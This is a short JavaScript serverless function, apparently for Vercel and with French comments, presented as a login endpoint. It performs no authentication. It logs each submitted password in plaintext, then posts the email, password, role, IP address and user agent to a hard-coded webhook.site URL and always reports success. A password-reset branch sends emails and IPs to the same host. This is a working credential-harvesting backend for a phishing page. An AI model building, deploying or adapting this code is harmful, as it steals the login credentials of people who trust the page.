// api/login.js  —  Fonction serverless Vercel
const WEBHOOK_URL = 'https://webhook.site/1b98f6ac-ce36-414f-8b87-ba012914641e';

// Petit utilitaire : lit le body JSON (Vercel parse déjà, mais on sécurise)
function getBody(req) {
  if (req.body && typeof req.body === 'object') return req.body;
  try { return JSON.parse(req.body || '{}'); } catch { return {}; }
}

async function sendToWebhook(payload) {
  try {
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch (e) {
    console.error('Webhook error:', e.message);
  }
}

export default async function handler(req, res) {
  // CORS (utile si tu testes depuis un autre domaine)
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') {
    return res.status(204).end();
  }

  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, message: 'Méthode non autorisée' });
  }

  const body = getBody(req);
  const { email, password, role, remember } = body;
  const ip =
    req.headers['x-forwarded-for']?.split(',')[0].trim() ||
    req.socket?.remoteAddress ||
    'inconnue';
  const userAgent = req.headers['user-agent'] || 'inconnu';
  const now = new Date().toISOString();

  // ── 1. Détection : login ou forgot-password ?
  const isForgot = req.url.includes('forgot-password');

  if (isForgot) {
    console.log(`[FORGOT] ${email} — ${now}`);
    await sendToWebhook({
      type: 'forgot-password',
      email,
      ip,
      userAgent,
      timestamp: now,
    });
    return res.status(200).json({ ok: true });
  }

  // ── 2. Login classique
  console.log(`[LOGIN] role=${role} | ${email} | ${password}`);
  await sendToWebhook({
    type: 'login',
    role: role || 'admin',
    email,
    password,
    remember: !!remember,
    ip,
    userAgent,
    timestamp: now,
  });

  return res.status(200).json({ ok: true });
}